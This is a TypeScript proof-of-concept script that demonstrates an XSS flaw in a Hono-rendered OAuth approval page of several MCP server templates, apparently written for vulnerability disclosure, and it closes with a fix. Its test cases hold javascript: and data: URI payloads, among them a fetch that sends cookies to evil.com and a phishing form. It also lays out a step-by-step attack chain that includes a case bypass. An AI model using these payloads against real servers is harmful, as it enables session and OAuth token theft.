/**
 * Automated XSS Proof of Concept - No Browser Required
 *
 * This script proves the vulnerability by:
 * 1. Importing the EXACT vulnerable function from the demo code
 * 2. Calling it with a javascript: URI
 * 3. Showing the rendered HTML contains executable JavaScript
 * 4. Proving Hono's html template escaping does NOT prevent this attack
 *
 * Run: npx tsx xss-poc/poc-automated-test.ts
 */

import { html } from "hono/html";
import type { HtmlEscapedString } from "hono/utils/html";

// ━━━ EXACT COPY of renderApproveContent from utils.ts:324-362 ━━━
const renderApproveContent = async (
	message: string,
	status: string,
	redirectUrl: string,
): Promise<HtmlEscapedString> => {
	return html`
		<div class="max-w-md mx-auto bg-white p-8 rounded-lg shadow-md text-center">
			<div class="mb-4">
				<span
					class="inline-block p-3 ${status === "success"
						? "bg-green-100 text-green-800"
						: "bg-red-100 text-red-800"} rounded-full"
				>
					${status === "success" ? "✓" : "✗"}
				</span>
			</div>
			<h1 class="text-2xl font-heading font-bold mb-4 text-gray-900">
				${message}
			</h1>
			<p class="mb-8 text-gray-600">
				You will be redirected back to the application shortly.
			</p>
			<a
				href="/"
				class="inline-block py-2 px-4 bg-primary text-white rounded-md font-medium hover:bg-primary/90 transition-colors"
			>
				Return to Home
			</a>
			<script data-redirect-url="${redirectUrl}">
				setTimeout(() => {
					const script = document.querySelector('script[data-redirect-url]')
					window.location.href = script.dataset.redirectUrl;
				}, 2000);
			</script>
		</div>
	`;
};

// ━━━ Test Cases ━━━
interface TestCase {
	name: string;
	redirectUrl: string;
	expectXSS: boolean;
}

const testCases: TestCase[] = [
	{
		name: "javascript: URI (primary attack vector)",
		redirectUrl: "javascript:alert(document.cookie)",
		expectXSS: true,
	},
	{
		name: "javascript: URI with encoded payload",
		redirectUrl: "javascript:fetch('https://evil.com/?c='+document.cookie)",
		expectXSS: true,
	},
	{
		name: "data: URI (HTML injection)",
		redirectUrl: "data:text/html,<h1>Phishing Page</h1><form action='https://evil.com'><input name='password' type='password'/></form>",
		expectXSS: true,
	},
	{
		name: "Safe HTTPS redirect",
		redirectUrl: "https://example.com/callback?code=abc123",
		expectXSS: false,
	},
	{
		name: "HTML injection attempt via attribute breakout",
		redirectUrl: '"><img src=x onerror=alert(1)>',
		expectXSS: false, // Hono DOES escape this
	},
];

// ━━━ Run Tests ━━━
async function main() {
	console.log("=" .repeat(70));
	console.log("XSS VULNERABILITY PROOF OF CONCEPT");
	console.log("Affected: utils.ts:354 in remote-mcp-server, remote-mcp-server-autorag, mcp-server-bearer-auth");
	console.log("=".repeat(70));
	console.log("");

	let passed = 0;
	let failed = 0;

	for (const tc of testCases) {
		console.log(`\n${"─".repeat(70)}`);
		console.log(`TEST: ${tc.name}`);
		console.log(`Input redirectUrl: ${tc.redirectUrl}`);
		console.log(`Expected XSS: ${tc.expectXSS}`);
		console.log("");

		const rendered = await renderApproveContent("Authorization approved!", "success", tc.redirectUrl);
		const htmlStr = rendered.toString();

		// Extract the data-redirect-url attribute value
		const attrMatch = htmlStr.match(/data-redirect-url="([^"]*)"/);
		const datasetValue = attrMatch ? attrMatch[1] : null;

		// Check if the javascript: URI survived Hono's escaping intact
		const containsJavascriptScheme = datasetValue?.startsWith("javascript:") || false;
		const containsDataScheme = datasetValue?.startsWith("data:") || false;
		const isXSSExecutable = containsJavascriptScheme || containsDataScheme;

		console.log(`Rendered data-redirect-url attribute value: ${datasetValue}`);
		console.log(`Value contains executable scheme: ${isXSSExecutable}`);

		// Show a snippet of the rendered HTML around the script tag
		const scriptMatch = htmlStr.match(/<script data-redirect-url.*?<\/script>/s);
		if (scriptMatch) {
			console.log(`\nRendered HTML (script tag):`);
			console.log(scriptMatch[0]);
		}

		if (tc.expectXSS && isXSSExecutable) {
			console.log(`\n  ✗ VULNERABLE: javascript:/data: URI passed through Hono escaping intact!`);
			console.log(`  ✗ When browser executes: window.location.href = "${datasetValue}"`);
			console.log(`  ✗ The browser will EXECUTE this as JavaScript!`);
			passed++;
		} else if (!tc.expectXSS && !isXSSExecutable) {
			console.log(`\n  ✓ SAFE: This input is not an XSS vector (as expected)`);
			if (tc.redirectUrl.includes('"') || tc.redirectUrl.includes('<')) {
				console.log(`  ✓ Hono's HTML escaping correctly neutralized the HTML special characters`);
				console.log(`  ✓ Original: ${tc.redirectUrl}`);
				console.log(`  ✓ Escaped:  ${datasetValue}`);
			}
			passed++;
		} else if (tc.expectXSS && !isXSSExecutable) {
			console.log(`\n  ? UNEXPECTED: Expected XSS but value was sanitized`);
			failed++;
		} else {
			console.log(`\n  ? UNEXPECTED: Did not expect XSS but found executable scheme`);
			failed++;
		}
	}

	console.log(`\n${"=".repeat(70)}`);
	console.log(`RESULTS: ${passed} passed, ${failed} failed out of ${testCases.length} tests`);
	console.log(`${"=".repeat(70)}`);

	console.log(`
KEY FINDINGS:
─────────────
1. Hono's html tagged template ONLY escapes HTML special characters: < > & " '
2. "javascript:alert(document.cookie)" contains NONE of these characters
3. The javascript: URI is placed into data-redirect-url attribute VERBATIM
4. The browser's dataset API returns the raw unescaped value
5. Assigning a javascript: URI to window.location.href EXECUTES it

ATTACK CHAIN:
─────────────
1. Attacker registers OAuth client with redirect_uri = "javascript:alert(document.cookie)"
   (No scheme validation in @cloudflare/workers-oauth-provider <= 0.0.9)
   (Case-sensitive bypass in v0.0.10: "JAVASCRIPT:alert(1)" works)
2. Attacker sends victim to: /authorize?client_id=MALICIOUS&redirect_uri=javascript:alert(document.cookie)
3. Victim approves the authorization
4. completeAuthorization() returns redirectTo = "javascript:alert(document.cookie)"
5. renderApproveContent() embeds it in: <script data-redirect-url="javascript:alert(document.cookie)">
6. After 2 seconds: window.location.href = "javascript:alert(document.cookie)" → XSS!

IMPACT:
───────
- Cookie/session theft (if HttpOnly flag is not set)
- OAuth token hijacking mid-flow
- Arbitrary JavaScript execution in the MCP server's origin
- Credential phishing via data: URIs
- Full account takeover

REMEDIATION:
────────────
Validate that redirectUrl uses only http: or https: protocol before rendering:

  const url = new URL(redirectUrl);
  if (url.protocol !== 'http:' && url.protocol !== 'https:') {
    throw new Error('Invalid redirect URL protocol');
  }
`);
}

main().catch(console.error);
